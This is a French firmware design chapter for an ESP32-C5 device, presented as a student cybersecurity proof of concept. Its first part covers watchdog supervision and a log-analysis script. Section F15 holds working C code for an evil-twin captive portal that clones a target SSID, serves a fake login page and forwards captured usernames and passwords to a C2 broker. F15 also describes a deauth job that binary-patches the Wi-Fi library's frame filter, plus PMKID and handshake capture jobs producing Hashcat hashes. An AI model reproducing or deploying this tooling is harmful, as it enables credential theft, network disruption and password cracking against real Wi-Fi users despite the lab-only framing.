- Seuils dans `app_config.h` : `HEAP_CRIT_WAIT_S` (600), `MQTT_RESTART_AFTER_S` (900), `HEALTH_PERIOD_S` (300), `SIGNAL_PERIOD_S` (60) ; à abaisser provisoirement pour F14-T4 et F14-T5.
- Ligne de santé : `I sup: santé up=…s ip=1 mqtt=1 rssi=-71 fix=3s int=300s q=0 sent=… lost=… fail=… rows=… nofix=… mq=connexions/déconnexions ppp=… hw=…`, suivie de `[santé] RAM interne …`.
- `status` : `rssi` (cache, absent avant la première lecture), `fix_age_s`, `failed`, `mqtt_restarts` en plus des champs de F13.
- F14-T1 : option `CONFIG_APP_F14_WDT_TEST` (boucle infinie dans `scan_task` après 3 sessions). F14-T2 : l'option `CONFIG_APP_F1_RESET_TEST` fournit déjà l'`abort()`.
- `tools/analyse_log.py` : démarrages, sessions faites / envoyées, lignes E regroupées, minimum de RAM (lignes `session` et `santé`).

**Script d'analyse du test de 24 h** — `tools/analyse_log.py` (sur le PC)

```python
# Usage : python tools/analyse_log.py monitor.log
import re, sys
mins, resets, errors = [], [], 0
for line in open(sys.argv[1], encoding="utf-8", errors="replace"):
    m = re.search(r"RAM interne.*?min\D*(\d+)", line)
    if m: mins.append(int(m.group(1)))
    m = re.search(r"reset (\w+)", line)
    if m: resets.append(m.group(1))
    if re.match(r"^E \(", line): errors += 1
print(f"mesures RAM : {len(mins)}, démarrages : {len(resets)} {resets}, lignes E : {errors}")
if len(mins) >= 20:
    q = len(mins) // 4
    a, b = sum(mins[q:2*q]) / q, sum(mins[-q:]) / q
    print(f"min RAM : 2e quart {a:.0f} o, dernier quart {b:.0f} o, écart {b - a:+.0f} o")
    print("OK" if b - a > -1024 else "BAISSE : chercher une fuite (F2-06)")
```

**Étapes de dev**

1. Options TWDT et core dump ; vérifier la partition `coredump` (`idf.py partition-table`).
2. Inscrire `scan_task` et `cloud_task` au TWDT ; provoquer un blocage volontaire (F14-T1) et lire le core dump (F14-T2).
3. `supervision_tick()` avec la ligne de santé seulement ; puis cache du signal.
4. `app_status_json()` dans `main`, branché sur la commande `status`.
5. F14-05 et F14-06, testés avec des seuils abaissés.
6. Test de 24 h en release, log complet enregistré, analyse par le script.

**Points d'attention.** Toute attente longue dans une tâche inscrite doit être découpée ou entrecoupée de `esp_task_wdt_reset()` : attente de l'intervalle (F10), redémarrage matériel du modem (F4), attente du PUBACK (F12). Ne jamais appeler `esp_task_wdt_reset()` depuis une tâche non inscrite (erreur `ESP_ERR_NOT_FOUND`). Le seuil `HEAP_CRIT_BYTES` doit rester supérieur à la plus grosse allocation du firmware (arbre cJSON, poignée de main TLS si activée). `esp_mqtt_client_stop()` ne doit pas être appelée depuis le handler MQTT : ici elle l'est depuis `cloud_task`, c'est correct. En debug, un `abort()` volontaire est le moyen le plus simple de vérifier toute la chaîne panic → core dump → reset.

**Logs.** I : ligne de santé toutes les 5 min (`I sup: up=7200s q=0 sent=24 lost=0 fail=1 rssi=-79`), suivie des lignes RAM et pile. W : RAM fragmentée, relance MQTT. E : redémarrage contrôlé. Après un panic : `Task watchdog got triggered` et la liste des tâches fautives, puis la pile d'appels.

**Debug.** `idf.py monitor` décode automatiquement les adresses de la pile d'appels (fichier ELF du build). `idf.py coredump-info` (résumé : tâche, registres, pile) et `idf.py coredump-debug` (GDB sur l'image du plantage). Pour un arrêt sur panic avec débogueur : `CONFIG_ESP_SYSTEM_PANIC_GDBSTUB=y` en debug, ou JTAG par l'USB intégré de l'ESP32-C5 (`idf.py openocd` puis `idf.py gdb`). Pendant le test de 24 h : `idf.py monitor --timestamps` puis Ctrl+T Ctrl+L pour enregistrer le log.

**RAM.** Supervision : quelques dizaines d'octets. Réponse `status` : ≈ 400 o de JSON. Core dump : en flash uniquement (64 Ko réservés).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F14-T1 | Robustesse | Build de test : `while (1) {}` dans `scan_task` après 3 sessions. | `Task watchdog got triggered` citant `scan_task` en moins de 35 s ; redémarrage ; F1 affiche `reset TASK_WDT`. |
| F14-T2 | Robustesse | `abort()` volontaire puis `idf.py coredump-info`. | Core dump lu ; la pile d'appels désigne la ligne de l'`abort()`. |
| F14-T3 | Système | Commande `status`. | Tous les champs de F14-04 présents et cohérents (heap\_big ≤ heap ; `up_s` croissant entre deux appels). |
| F14-T4 | Robustesse | `HEAP_CRIT_BYTES` provisoirement au-dessus du plus gros bloc. | W immédiat, E et redémarrage après 10 min. |
| F14-T5 | Robustesse | Broker indisponible (mauvaise URI en test), délai F14-06 abaissé à 2 min. | Relance du client journalisée toutes les 2 min ; aucun redémarrage. |
| F14-T6 | Endurance | 24 h en release, intervalle 300 s, log enregistré, `analyse_log.py`. | 1 seul démarrage ; écart du minimum de RAM > −1 Ko ; ≥ 280 sessions reçues ; toute ligne E expliquée. |
| F14-T7 | Endurance | 24 h avec 3 coupures d'antenne de 10 min. | Reprises sans redémarrage ; pertes de sessions égales à celles journalisées. |

## F15 — Gestionnaire de radio et travaux Wi-Fi

**Objectif.** Faire de la radio Wi-Fi une ressource à propriétaire unique. Le scan en est le propriétaire par défaut ; toute autre fonction qui a besoin du Wi-Fi (portail de maintenance, connexion à un réseau, et plus tard OTA, sniffer…) est un **travail** qui emprunte la radio via un arbitre, s'exécute seul, puis la rend ; le scan reprend alors à l'identique. Tout passe par un seul point de contrôle, ce qui rend l'ajout de fonctions local et sûr.

**Périmètre.** Projet de master cybersécurité, preuve de concept, matériel et réseaux de l'étudiant uniquement. Cette section couvre l'arbitre, un travail `evil` qui clone un SSID (page de connexion factice, identifiants remontés sur `ack`), la connexion du boîtier à ses propres réseaux et un travail `deauth` borné — usage laboratoire/matériel autorisé uniquement, voir le cadre d'usage.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F15-01 | Un seul propriétaire de la radio à la fois ; le scan est le propriétaire par défaut. Tout accès `esp_wifi` de mode passe par l'arbitre (`radio_task`). | DOIT | T, I |
| F15-02 | `radio_submit(job)` met un travail en file ; le handler MQTT ne fait qu'appeler `radio_submit()` ou `radio_stop_current()` et répond `pending`. | DOIT | T |
| F15-03 | L'arbitre n'acquiert la radio qu'au point de repos de `scan_task` (fin de la session en cours) ; jamais en plein scan. | DOIT | T |
| F15-04 | Chaque travail déclare le mode `esp_wifi` dont il a besoin ; après acquisition et exécution, l'arbitre **force** le retour en `WIFI_MODE_STA` et ré-applique les réglages de scan, même si le travail échoue. | DOIT | T |
| F15-05 | Travail `evil` : SoftAP **ouvert** clonant un SSID fourni, DHCP, DNS → boîtier, redirection des URL de détection d'OS, `esp_http_server` ; page de connexion factice (lab) qui remonte les identifiants sur `ack`. Le portail de configuration n'est plus exposé. | DOIT | T |
| F15-06 | Chaque travail a une durée max (`max_s`) : la radio revient au scan à l'échéance ou sur `radio_stop_current()`. | DOIT | T |
| F15-07 | Travail `sta` : connexion du boîtier à un réseau fourni, résultat renvoyé, sans perdre la liaison 4G. | DEVRAIT | T |
| F15-08 | Sécurité : toute commande qui soumet un travail (via le C2) exige le jeton du broker (F13-07) ; le portail ouvert ne relaie aucune commande d'administration ; durée bornée (`max_s`). | DOIT | T |
| F15-09 | Wi-Fi gardé initialisé (pas de `deinit` entre travaux) ; le BLE et la 4G continuent pendant un travail. | DOIT | T |
| F15-10 | Aucune session perdue ni redémarrage lors des transitions ; pic de RAM borné par le travail le plus lourd (exclusivité). | DOIT | T, A |
| F15-11 | Travail `deauth` (lab) : cible et canal validés, durée bornée, retour au scan et résultat sur `ack`. | DOIT | T |
| F15-12 | La FIFO possède une copie privée des paramètres de chaque travail ; si le scan ne se gare pas ou si le mode est refusé, le travail est annulé sans toucher la radio. | DOIT | T, I |
| F15-13 | Travail `pmkid` (lab) : association WPA2 avec un mot de passe factice, écoute du EAPOL M1 et publication d'un hash Hashcat 22000 `WPA*01*` sur `ack` (`cmd:"pmkid"`). Aucune deauth et aucun repli vers `handshake`. | DOIT | T, I |
| F15-14 | Travail `handshake` (lab) : rafales de deauth puis capture d'une paire M1+M2 d'un vrai client et publication d'un hash `WPA*02*` sur `ack` (`cmd:"handshake"`). Aucune association et aucune phase PMKID. | DOIT | T, I |

**Possible / pas possible.** Une seule radio Wi-Fi : exclusivité stricte, un travail à la fois. Un travail qui ouvre un SoftAP ou se connecte en STA verrouille le canal : le scan ne peut pas tourner en même temps, d'où la pause. Le BLE (NimBLE) et la 4G (UART du modem) sont indépendants et continuent. L'exclusivité a un avantage : le pic de RAM n'est jamais « scan + tous les travaux » mais « scan + le travail le plus lourd », donc on dimensionne pour le pire travail seul. Une variante de scan (canal précis, dwell plus long) **n'est pas** un travail : c'est du scan paramétré, ça étend F8 sans passer par l'arbitre. Une fonction purement BLE ne passe pas non plus par l'arbitre Wi-Fi.

**Deux captures WPA2 indépendantes.** `pmkid` (hash `WPA*01*`) et `handshake` (hash `WPA*02*`) sont deux commandes distinctes, avec `bssid`, `ssid`, `ch` et `dur` ; il n'existe **aucune commande radio unifiée** (« capture WPA2 ») et **aucun repli automatique**. `pmkid` s'associe à l'AP ciblé avec un mot de passe factice et lit le KDE PMKID dans le M1, sans deauth ; `handshake` réveille les clients par des rafales de deauth puis retient la paire M1+M2, sans association ni phase PMKID. Chaque travail publie son propre ack : `{"cmd":"pmkid","ok":…,"bssid":…,"ssid":…,"hc22000":"WPA*01*…"}` (hash vide et `ok:false` si rien avant `dur`), ou `{"cmd":"handshake","bssid":…,"ssid":…,"sta":…,"hash":"WPA*02*…"}` (en cas d'échec, seul l'ack de fin `{"cmd":"job","job":"handshake","ok":false,…}` est publié). Un ack `{"cmd":"capture","ssid":…,"user":…,"pass":…}` vient uniquement de la page factice du portail `evil` et ne doit pas être confondu avec un hash WPA.

**Limite TestLabAP (PMKID).** TestLabAP utilise Hostapd 2.11 avec `wpa_key_mgmt=WPA-PSK`. Dans la construction PTKSTART de Hostapd, l'ajout du KDE PMKID dans le M1 est prévu pour certains chemins IEEE802.1X/OWE/SAE, mais pas pour ce chemin WPA-PSK : le M1 ne contient pas le KDE constructeur `00:0F:AC` type 4 attendu (Key Data vide). Le timeout PMKID est donc normal sur cette cible. `disable_pmksa_caching=0`, `okc=1` et `ieee80211w=0` ne corrigent pas ce comportement, et il n'existe pas de correction uniquement par `hostapd.conf`. Garder TestLabAP pour les tests Handshake et PMKID négatif ; un PMKID positif exige un AP de laboratoire qui annonce réellement ce KDE ou une variante de Hostapd patchée/recompilée pour WPA-PSK. Ne pas modifier le firmware PMKID sur la seule base de ce timeout.

**Modèle** — `components/control/include/radio.h`

```c
#include <stddef.h>
#include "esp_wifi_types.h"
#include "esp_err.h"

typedef struct {
    const char *name;                 // pour les logs et l'état
    wifi_mode_t needs;                 // mode pré-appliqué par l'arbitre (APSTA, STA…)
    esp_err_t (*run)(void *arg);       // cycle de vie complet du travail ; rend la main quand il a fini
    void      *arg;                    // copié dans la FIFO par radio_submit()
    size_t     arg_size;               // taille de la copie ; 0 si arg == NULL
    uint32_t   max_s;                  // retour forcé au scan ; 0 = pas d'échéance (arrêt explicite)
} radio_job_t;

esp_err_t radio_start(void);           // crée radio_task ; avant session_start()
esp_err_t radio_submit(const radio_job_t *job);   // non bloquant (handler MQTT)
void      radio_stop_current(void);    // demande l'arrêt du travail en cours (resume/stop)
void      radio_scan_gate(void);       // appelée par scan_task en haut de sa boucle
// À l'usage des travaux :
bool      radio_should_stop(void);     // le travail sonde ce drapeau pour se terminer
void      radio_touch(uint32_t s);     // réarme l'échéance (ex. requête HTTP reçue)
void      radio_wdt_reset(void);       // nourrit le watchdog depuis un travail
```

**Déroulé d'un travail** (acquérir → exécuter → rendre)

1. Une commande (F13) appelle `radio_submit()` : le travail et **une copie de ses paramètres** entrent en file, `radio_task` est réveillée, le handler répond `pending`. Rien ne touche la radio.
2. `radio_task` prend le travail, lève `RADIO_HELD` et attend que `scan_task` se gare (bit `SCAN_PARKED`). Si `scan_task` est au milieu d'une session, elle la **termine** d'abord (F15-03) ; l'arbitre attend au plus une session. Au-delà, il annule le travail avec `ESP_ERR_TIMEOUT`, sans changer le mode Wi-Fi.
3. `scan_task` garée, l'arbitre applique le mode demandé (`esp_wifi_set_mode(needs)`), arme l'échéance `max_s`, puis appelle `job->run()`. Si le mode est refusé, le travail est annulé sans appeler `run()`.
4. `run()` vit tant qu'il a la radio (le portail sert jusqu'à inactivité ou `stop` ; un OTA télécharge puis rend). Il sonde `radio_should_stop()` et nourrit le watchdog.
5. À son retour, l'arbitre **force** `WIFI_MODE_STA` et ré-applique pays/bande (filet, même si le travail a échoué), puis efface `RADIO_HELD`. `scan_task` reprend sa boucle ; rien n'a été détruit, donc elle repart à l'identique.

**Implémentation** — `components/control/radio.c` (`REQUIRES core cloud esp_wifi` ; `PRIV_REQUIRES esp_timer esp_event esp_http_server lwip esp_netif`)

```c
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/event_groups.h"
#include "freertos/semphr.h"
#include "esp_wifi.h"
#include "esp_timer.h"
#include "esp_task_wdt.h"
#include "esp_log.h"
#include "radio.h"
#include "app_config.h"   // WIFI_COUNTRY, SESSION_MAX_MS, RADIO_TASK_PRIO/STACK, RADIO_QUEUE_LEN

#define RADIO_HELD   (1u << 0)      // un travail possède (ou réclame) la radio
#define SCAN_PARKED  (1u << 1)      // scan_task est garée, hors de tout appel esp_wifi
#define QDEPTH RADIO_QUEUE_LEN

static const char *TAG = "radio";
typedef union {
    max_align_t align;
    uint8_t bytes[RADIO_JOB_ARG_MAX];
} radio_arg_storage_t;
typedef struct {
    radio_job_t job;
    radio_arg_storage_t arg;
} queued_job_t;

static EventGroupHandle_t g_eg;
static SemaphoreHandle_t  g_qlock;
static queued_job_t s_q[QDEPTH];
static int s_head, s_tail;
static TaskHandle_t s_task;
static volatile bool s_stop;
static esp_timer_handle_t s_deadline;

// --- côté scan_task : se garer tant qu'un travail tient la radio (découpé pour le watchdog) ---
void radio_scan_gate(void)
{
    while (xEventGroupGetBits(g_eg) & RADIO_HELD) {
        xEventGroupSetBits(g_eg, SCAN_PARKED);
        vTaskDelay(pdMS_TO_TICKS(250));  // RADIO_HELD vaut déjà 1 : ne pas l'attendre ici
        esp_task_wdt_reset();
    }
    xEventGroupClearBits(g_eg, SCAN_PARKED);
}

// --- API pour les travaux ---
bool radio_should_stop(void) { return s_stop; }
void radio_wdt_reset(void)   { esp_task_wdt_reset(); }
void radio_touch(uint32_t s) { if (s) { esp_timer_stop(s_deadline); esp_timer_start_once(s_deadline, (uint64_t)s * 1000000); } }
void radio_stop_current(void){ s_stop = true; xTaskNotifyGive(s_task); }
static void deadline_cb(void *a) { s_stop = true; }

// --- soumission (handler MQTT) : les paramètres appartiennent ensuite à la FIFO ---
esp_err_t radio_submit(const radio_job_t *job)
{
    if (!job || !job->run || !job->name || job->arg_size > RADIO_JOB_ARG_MAX ||
        (job->arg_size && !job->arg) || (!job->arg_size && job->arg))
        return ESP_ERR_INVALID_ARG;
    esp_err_t err = ESP_FAIL;
    xSemaphoreTake(g_qlock, portMAX_DELAY);
    int next = (s_tail + 1) % QDEPTH;
    if (next != s_head) {
        queued_job_t *slot = &s_q[s_tail];
        slot->job = *job;
        if (job->arg_size) {
            memcpy(slot->arg.bytes, job->arg, job->arg_size);
            slot->job.arg = slot->arg.bytes;
        }
        s_tail = next;
        err = ESP_OK;
    }                                                                           // sinon file pleine
    xSemaphoreGive(g_qlock);
    if (err == ESP_OK) xTaskNotifyGive(s_task);
    else ESP_LOGW(TAG, "file de travaux pleine, \"%s\" refusé", job->name);
    return err;
}

static bool dequeue(queued_job_t *out)
{
    bool ok = false;
    xSemaphoreTake(g_qlock, portMAX_DELAY);
    if (s_head != s_tail) {
        *out = s_q[s_head];
        if (out->job.arg_size) out->job.arg = out->arg.bytes;  // copie privée de radio_task
        s_head = (s_head + 1) % QDEPTH;
        ok = true;
    }
    xSemaphoreGive(g_qlock);
    return ok;
}

static void restore_scan_wifi(void)                 // filet : la radio revient toujours au scan
{
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_set_country_code(WIFI_COUNTRY, true);
    esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
}

static void run_job(const radio_job_t *j)
{
    s_stop = false;
    xEventGroupSetBits(g_eg, RADIO_HELD);                                    // réclame la radio
    esp_err_t err = ESP_ERR_TIMEOUT;
    if (!(xEventGroupWaitBits(g_eg, SCAN_PARKED, pdFALSE, pdTRUE,
                              pdMS_TO_TICKS(SESSION_MAX_MS + 5000)) & SCAN_PARKED)) {
        ESP_LOGE(TAG, "%s : scan_task pas garée, travail annulé", j->name); // échec fermé
    } else {
        err = j->needs ? esp_wifi_set_mode(j->needs) : ESP_OK;
        if (err == ESP_OK) {
            if (j->max_s) esp_timer_start_once(s_deadline, (uint64_t)j->max_s * 1000000);
            ESP_LOGI(TAG, "travail \"%s\" : radio acquise", j->name);
            err = j->run(j->arg);                                           // sonde radio_should_stop()
        }
        esp_timer_stop(s_deadline);
        restore_scan_wifi();
    }
    xEventGroupClearBits(g_eg, RADIO_HELD);                                  // scan_task reprend
    ESP_LOGI(TAG, "travail \"%s\" : terminé (%s)", j->name, esp_err_to_name(err));
    cloud_publish_job_state(j->name, err);                                  // -> ecole/<id>/ack
}

static void radio_task(void *arg)
{
    esp_task_wdt_add(NULL);
    queued_job_t current;
    for (;;) {
        ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(5000));
        esp_task_wdt_reset();
        while (dequeue(&current)) run_job(&current.job); // file vide => scan libre
    }
}

esp_err_t radio_start(void)
{
    g_eg = xEventGroupCreate();
    g_qlock = xSemaphoreCreateMutex();
    esp_timer_create(&(esp_timer_create_args_t){ .callback = deadline_cb, .name = "radio_dl" }, &s_deadline);
    if (!g_eg || !g_qlock) return ESP_ERR_NO_MEM;
    return xTaskCreate(radio_task, "radio_task", RADIO_TASK_STACK, NULL, RADIO_TASK_PRIO, &s_task) == pdPASS ? ESP_OK : ESP_ERR_NO_MEM;
}
```

Dans `scan_task` (F10), une seule ligne à ajouter en haut de la boucle, avant toute lecture radio : `radio_scan_gate();`. C'est le seul lien entre le scan et l'arbitre.

**Les travaux de ce périmètre** — `components/control/jobs.c`

```c
#include "radio.h"
#include "portal.h"
#include "esp_wifi.h"
#include "app_config.h"

// --- portal : SoftAP + portail captif + serveur HTTP, jusqu'à inactivité (max_s) ou stop ---
static esp_err_t job_portal(void *arg)
{
    if (portal_wifi_start() != ESP_OK) return ESP_ERR_NO_MEM;   // marche arrière si pas assez de RAM
    portal_dns_start();
    portal_http_start();
    ESP_LOGI("portal", "SoftAP \"%s\", http://192.168.4.1/", AP_SSID);
    while (!radio_should_stop()) { vTaskDelay(pdMS_TO_TICKS(500)); radio_wdt_reset(); }
    portal_http_stop();
    portal_dns_stop();
    portal_wifi_stop();
    return ESP_OK;
}

// --- idle (pause) : tient la radio au repos jusqu'à resume ---
static esp_err_t job_idle(void *arg)
{
    while (!radio_should_stop()) { vTaskDelay(pdMS_TO_TICKS(500)); radio_wdt_reset(); }
    return ESP_OK;
}

// --- sta : connecte le boîtier à un réseau fourni, attend l'IP, puis rend la radio ---
struct sta_arg { char ssid[33], pass[64]; int timeout_s; };
static esp_err_t job_sta(void *arg)
{
    struct sta_arg *a = arg;
    wifi_config_t w = { 0 };
    strlcpy((char *)w.sta.ssid, a->ssid, sizeof w.sta.ssid);
    strlcpy((char *)w.sta.password, a->pass, sizeof w.sta.password);
    ESP_RETURN_ON_ERROR(esp_wifi_set_config(WIFI_IF_STA, &w), "sta", "config");
    ESP_LOGW("sta", "tentative \"%s\" (le scan est en pause)", a->ssid);
    ESP_RETURN_ON_ERROR(esp_wifi_connect(), "sta", "connect");
    return sta_wait_ip(a->timeout_s);     // bit WIFI_EVENT_STA_GOT_IP ou ESP_ERR_TIMEOUT
}

// soumissions, appelées par on_command() (F13)
esp_err_t job_submit_portal(uint32_t dur_s)
{ return radio_submit(&(radio_job_t){ .name="portal", .needs=WIFI_MODE_APSTA, .run=job_portal, .max_s=dur_s?dur_s:MAINT_TIMEOUT_S }); }
esp_err_t job_submit_pause(void)
{ return radio_submit(&(radio_job_t){ .name="pause", .needs=WIFI_MODE_STA, .run=job_idle, .max_s=0 }); }
esp_err_t job_submit_sta(struct sta_arg *a)
{ return radio_submit(&(radio_job_t){ .name="sta", .needs=WIFI_MODE_APSTA, .run=job_sta, .arg=a, .arg_size=sizeof *a, .max_s=60 }); }
```

Ajouter une fonction Wi-Fi plus tard = écrire un `job_xxx()` + une commande qui le soumet. L'arbitrage, la pause du scan, le switch de mode et le retour au scan sont écrits une fois ici.

**Portail captif** — `components/control/portal.c` (DNS captif vérifié sur PC, HTTP) ; appelé par `job_portal`.

```c
static esp_netif_t *s_ap_netif;        // créé une seule fois, jamais détruit

esp_err_t portal_wifi_start(void)      // l'arbitre a déjà mis WIFI_MODE_APSTA
{
    if (!s_ap_netif) s_ap_netif = esp_netif_create_default_wifi_ap();   // netif AP + serveur DHCP
    wifi_config_t ap = { .ap = { .channel = AP_CHANNEL, .max_connection = AP_MAX_CONN, .authmode = WIFI_AUTH_WPA2_PSK } };
    strlcpy((char *)ap.ap.ssid, AP_SSID, sizeof ap.ap.ssid);
    ap.ap.ssid_len = strlen(AP_SSID);
    ap.ap.password[0] = '\0';                 // réseau ouvert
    return esp_wifi_set_config(WIFI_IF_AP, &ap);                        // le SoftAP monte (wifi déjà démarré)
}
void portal_wifi_stop(void) { /* l'arbitre forcera WIFI_MODE_STA au retour ; rien à faire ici */ }

// Répond à toute requête DNS par 192.168.4.1 (copie l'entête + la question, ajoute une réponse A)
static int dns_reply(uint8_t *p, int n, int cap)
{
    if (n < 12 || n + 16 > cap) return -1;
    p[2] = 0x81; p[3] = 0x80; p[6] = 0; p[7] = 1; p[8] = p[9] = p[10] = p[11] = 0;
    uint8_t *a = p + n;
    a[0]=0xC0; a[1]=0x0C; a[2]=0; a[3]=1; a[4]=0; a[5]=1;
    a[6]=a[7]=a[8]=0; a[9]=60; a[10]=0; a[11]=4; a[12]=192; a[13]=168; a[14]=4; a[15]=1;
    return n + 16;
}
// dns_task : recvfrom sur le port 53, dns_reply, sendto ; portal_dns_stop() ferme le socket (débloque recvfrom)

static esp_err_t h_redirect(httpd_req_t *r)     // /generate_204, /hotspot-detect.html, /connecttest.txt…
{
    httpd_resp_set_status(r, "302 Found");
    httpd_resp_set_hdr(r, "Location", "http://192.168.4.1/");
    httpd_resp_send(r, NULL, 0);
    return ESP_OK;
}
static esp_err_t h_index(httpd_req_t *r)        // page de connexion factice (SSID cible)
{
    radio_touch(MAINT_TIMEOUT_S);               // repousse l'échéance du travail
    httpd_resp_set_type(r, "text/html");
    httpd_resp_set_hdr(r, "Cache-Control", "no-store");
    char esc[200];
    html_escape(esc, sizeof esc, s_ssid);
    httpd_resp_sendstr_chunk(r, EVIL_HEAD);
    httpd_resp_sendstr_chunk(r, esc);
    httpd_resp_sendstr_chunk(r, EVIL_TAIL);
    httpd_resp_sendstr_chunk(r, NULL);          // fin de la réponse
    return ESP_OK;
}
static esp_err_t h_login(httpd_req_t *r)        // identifiants soumis -> C2 (lab uniquement)
{
    char body[256];
    int n = httpd_req_recv(r, body, sizeof body - 1);
    if (n <= 0) return ESP_FAIL;
    body[n] = '\0';
    cJSON *o = depth_ok(body, n) ? cJSON_Parse(body) : NULL;   // garde de profondeur
    /* … extraction de "u" et "p", puis : */
    cloud_publish_capture(s_ssid, user, pass); // -> ecole/<id>/ack, jamais journalisé en série
    cJSON_Delete(o);
    httpd_resp_sendstr(r, "{\"ok\":true}");
    return ESP_OK;
}
// portal_http_start() enregistre "/" (h_index), "/login" (POST) et "/*" (h_redirect, wildcard)
```

**Handler de commandes** (ajouté à `on_command()`, F13 ; jeton vérifié en amont) :

```c
if (strcmp(cmd, "evil") == 0) {       // {"cmd":"evil","ssid":"cible","dur":600}
    const cJSON *d = cJSON_GetObjectItemCaseSensitive(req, "dur");
    const cJSON *ssid = cJSON_GetObjectItemCaseSensitive(req, "ssid");
    ESP_RETURN_ON_ERROR(job_submit_evil(ssid->valuestring,
                                       cJSON_IsNumber(d) ? (uint32_t)d->valuedouble : 0), "main", "evil");
    cJSON_AddStringToObject(rep, "state", "pending");  return ESP_OK;
}
if (strcmp(cmd, "pause")  == 0) { cJSON_AddStringToObject(rep, "state", "pending"); return job_submit_pause(); }
if (strcmp(cmd, "resume") == 0) { radio_stop_current(); return ESP_OK; }   // arrête le travail en cours
if (strcmp(cmd, "sta") == 0)    { /* copier ssid/pass dans un struct sta_arg local, puis job_submit_sta() */ }
```

Ordre de démarrage dans `app_main` : `radio_start()` **avant** `session_start()`. `app_config.h` : `AP_SSID`, `AP_CHANNEL`, `AP_MAX_CONN`, `MAINT_TIMEOUT_S`, `SESSION_MAX_MS`, `RADIO_TASK_PRIO`, `RADIO_TASK_STACK`, `RADIO_QUEUE_LEN`, `RADIO_JOB_ARG_MAX`, `DEAUTH_MAX_S`, `DEAUTH_DEFAULT_S`, `DEAUTH_BURST`, `DEAUTH_BURST_MS`, `DEAUTH_PERIOD_MS`, `PORTAL_DNS_STACK`, `PORTAL_DNS_PORT`, `PORTAL_HTTP_STACK`, `PORTAL_HTTP_SOCKETS`, `STA_TIMEOUT_S` ; `secrets.h` : identifiants MQTT et PIN SIM. La page factice (`EVIL_HEAD`/`EVIL_TAIL`) est du contenu, pas un réglage : chaînes `static const` dans `portal.c`. `cloud_publish_job_state()` publie le nom du travail et son résultat sur `ack` ; `cloud_publish_capture()` publie les identifiants soumis.

**Mise en œuvre (2026-12-07)**

Implémenté dans `components/control/` : `radio.c` (arbitre + file + porte), `jobs.c` (travaux
`evil`, `pause`, `sta`), `portal.c` (SoftAP ouvert clonant le SSID cible, DNS captif, HTTP, page de
connexion factice). Travail `deauth` (lab) : `{"cmd":"deauth","bssid":"aa:bb:…","ch":N,"dur":≤60}` — mode STA, canal ciblé, rafales bornées (`DEAUTH_BURST`, `DEAUTH_PERIOD_MS`), aucune écriture NVS. La bibliothèque WiFi d'ESP-IDF filtrant les trames brutes 0xC0, le projet patche `libnet80211.a` (prologue de `ieee80211_raw_frame_sanity_check()` remplacé par `li a0,0 ; ret`) via `tools/patch_deauth.py`, avec sauvegarde/restauration — méthode reprise de `l3tchupkt/esp32-deauth-bypass`. Le seul SoftAP est le travail `evil` (`{"cmd":"evil","ssid":…,"dur":…}`) :
`cloud_publish_capture()` remonte les identifiants soumis sur `ack`. Le portail de configuration
(commande `web`) et son relais `/api/cmd` ont été retirés (décision produit) ; l'ACL du broker reste
donc en lecture seule sur `cmd` pour le module. Ajouts : `cloud_publish_job_state()` /
`cloud_publish_capture()` dans `cloud`, commandes `evil` / `pause` / `resume` / `sta` dans
`on_command()`, `radio_scan_gate()` dans `scan_task` (haut de boucle **et** attente d'intervalle),
netifs STA/AP créés dans `radio_start()`. Écarts assumés par rapport à ce chapitre : `esp_wifi` en `REQUIRES`
public (radio.h expose `wifi_mode_t` et le contrôle d'include d'IDF 6.x l'impose) ; porte appelée aussi
pendant l'attente d'intervalle (sinon un travail attendrait la fin de l'intervalle, jusqu'à 3600 s) ;
`cloud_publish_job_state()` au lieu de `radio_publish_state()` ; **SoftAP ouvert sans mot de passe** (décision produit), page factice sans jeton : les seules commandes sont celles du C2 authentifié.

Travaux `pmkid` et `handshake` (lab) ajoutés dans `jobs.c` et `eapol.c`, avec les commandes `{"cmd":"pmkid","bssid":…,"ssid":…,"ch":…,"dur":…}` et `{"cmd":"handshake",…}` (mêmes champs). `pmkid` publie `cloud_publish_pmkid()` (`cmd:"pmkid"`, `ok`, `bssid`, `ssid`, `hc22000`) ; `handshake` publie `cloud_publish_handshake()` (`cmd:"handshake"`, `bssid`, `ssid`, `sta`, `hash`). Le résultat terrain sur TestLabAP (handshake `WPA*02*` affiché, PMKID négatif après 15 s) et la recette à exécuter sont dans `docs/journal.md`.

Revue de robustesse : `radio_job_t.arg_size` permet à la FIFO de copier chaque contexte dans son
stockage aligné (`RADIO_JOB_ARG_MAX` = 128 o) ; les anciens tampons statiques partagés sont supprimés.
Le travail courant utilise une copie privée, donc un emplacement de file réutilisé ne peut pas modifier
ses paramètres. L'attente de `SCAN_PARKED` et le changement de mode sont en échec fermé : en cas
d'échec, `run()` n'est pas appelé et le résultat est publié sur `ack`. Aucun test F15-Tx exécuté à ce jour :
la liste et les critères sont dans `docs/journal.md`.

**Étapes de dev**

1. `radio.c` (file, gate, `run_job` sans vrai travail) : un travail factice qui attend 5 s doit garer puis libérer `scan_task` (F15-T1).
2. Brancher `radio_scan_gate()` dans `scan_task` ; vérifier la reprise à l'identique (F15-T2).
3. Travail `pause` + commande `pause` / `resume`.
4. Travail `portal` : SoftAP, DNS captif, HTTP, pont vers MQTT (F15-T3, F15-T4).
5. Travail `sta` vers un de tes réseaux (F15-T5).
6. Deux travaux soumis coup sur coup : vérifier la sérialisation (F15-T6).
7. Mesures RAM par travail ; vérifier le retour du minimum après chaque travail (F15-T7).

